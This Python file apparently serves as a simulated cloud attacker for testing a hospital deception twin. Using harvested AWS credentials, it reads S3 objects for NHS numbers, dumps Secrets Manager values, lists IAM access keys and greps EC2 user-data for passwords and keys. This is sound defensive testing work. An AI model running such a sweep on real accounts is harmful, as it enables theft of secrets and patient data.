"""A scripted boto3 attacker that has pivoted from the web labyrinth to the
cloud: it holds AWS credentials (harvested from the hospital twin's .env) and an
endpoint, and sweeps the account the way a real cloud-recon tool would.

It does not know which account it is in. Pointed at the twin it drains bait;
pointed at the locked-down real account it should come away with nothing.
"""
import base64
import gzip
import json
import re

NHS_RE = re.compile(r"\b\d{3} \d{3} \d{4}\b")
# secrets a smart attacker greps out of EC2 user-data: AWS keys, passwords, conn strings
SECRET_RE = re.compile(
    r"(AKIA[A-Z0-9]{16}"
    r"|[A-Za-z0-9_]*(?:PASS|PASSWORD|SECRET|TOKEN)[A-Za-z0-9_]*\s*=\s*\S+"
    r"|postgres://[^\s'\"]+)", re.I)


class CloudAttacker:
    name = "cloud_recon"

    def __init__(self, s3=None, sts=None, sm=None, iam=None, ec2=None):
        self.s3, self.sts, self.sm, self.iam, self.ec2 = s3, sts, sm, iam, ec2
        self.report = {"identity": None, "buckets": [], "objects_read": [], "secrets": [],
                       "iam_users": [], "access_keys": [], "nhs_numbers": [],
                       "vpcs": [], "instances": [], "open_ingress": [], "userdata_secrets": [],
                       "errors": []}

    def _try(self, label, fn):
        try:
            return fn()
        except Exception as e:
            self.report["errors"].append(f"{label}: {type(e).__name__}")
            return None

    def run(self):
        r = self.report
        who = self._try("sts", lambda: self.sts.get_caller_identity())
        if who:
            r["identity"] = {"Account": who.get("Account"), "Arn": who.get("Arn")}
        # S3 sweep
        bl = self._try("s3.list_buckets", lambda: self.s3.list_buckets()) or {}
        for b in bl.get("Buckets", []):
            name = b["Name"]
            r["buckets"].append(name)
            objs = self._try(f"list:{name}", lambda: self.s3.list_objects_v2(Bucket=name)) or {}
            for o in objs.get("Contents", [])[:120]:
                key = o["Key"]
                body = self._try(f"get:{name}/{key}", lambda: self.s3.get_object(Bucket=name, Key=key)["Body"].read())
                if body is None:
                    continue
                r["objects_read"].append(f"{name}/{key}")
                if key.endswith(".gz"):
                    try:
                        body = gzip.decompress(body)
                    except Exception:
                        pass
                text = body.decode("utf-8", "replace")
                r["nhs_numbers"] += NHS_RE.findall(text)
        # Secrets Manager
        sl = self._try("sm.list_secrets", lambda: self.sm.list_secrets()) or {}
        for s in sl.get("SecretList", []):
            val = self._try(f"getsecret:{s['Name']}", lambda: self.sm.get_secret_value(SecretId=s["Name"]).get("SecretString"))
            r["secrets"].append({"name": s["Name"], "value": val})
        # IAM
        ul = self._try("iam.list_users", lambda: self.iam.list_users()) or {}
        for u in ul.get("Users", []):
            r["iam_users"].append(u["UserName"])
            ak = self._try(f"keys:{u['UserName']}", lambda: self.iam.list_access_keys(UserName=u["UserName"])) or {}
            for k in ak.get("AccessKeyMetadata", []):
                r["access_keys"].append(k["AccessKeyId"])
        # EC2: map the network, then rifle user-data (the classic secret-leak path)
        if self.ec2 is not None:
            self._ec2_recon(r)
        r["nhs_numbers"] = sorted(set(r["nhs_numbers"]))
        r["userdata_secrets"] = sorted(set(r["userdata_secrets"]))
        return r

    def _name(self, obj):
        for t in obj.get("Tags", []):
            if t["Key"] == "Name":
                return t["Value"]
        return obj.get("InstanceId") or obj.get("VpcId") or "?"

    def _ec2_recon(self, r):
        vl = self._try("ec2.describe_vpcs", lambda: self.ec2.describe_vpcs()) or {}
        for v in vl.get("Vpcs", []):
            r["vpcs"].append({"id": v["VpcId"], "cidr": v.get("CidrBlock"), "name": self._name(v)})
        # security groups: flag anything open to the world
        gl = self._try("ec2.describe_security_groups", lambda: self.ec2.describe_security_groups()) or {}
        for g in gl.get("SecurityGroups", []):
            for p in g.get("IpPermissions", []):
                if any(rg.get("CidrIp") == "0.0.0.0/0" for rg in p.get("IpRanges", [])):
                    r["open_ingress"].append(f"{g.get('GroupName')}:{p.get('FromPort')}/tcp<-0.0.0.0/0")
        # instances + user-data
        il = self._try("ec2.describe_instances", lambda: self.ec2.describe_instances()) or {}
        for res in il.get("Reservations", []):
            for inst in res.get("Instances", []):
                iid = inst["InstanceId"]
                r["instances"].append({"id": iid, "name": self._name(inst),
                                       "type": inst.get("InstanceType"),
                                       "ip": inst.get("PrivateIpAddress")})
                ud = self._try(f"userdata:{iid}",
                               lambda: self.ec2.describe_instance_attribute(InstanceId=iid, Attribute="userData"))
                raw = (ud or {}).get("UserData", {}).get("Value")
                if not raw:
                    continue
                try:
                    text = base64.b64decode(raw).decode("utf-8", "replace")
                except Exception:
                    text = raw
                for m in SECRET_RE.findall(text):
                    r["userdata_secrets"].append(m.strip())
        return r
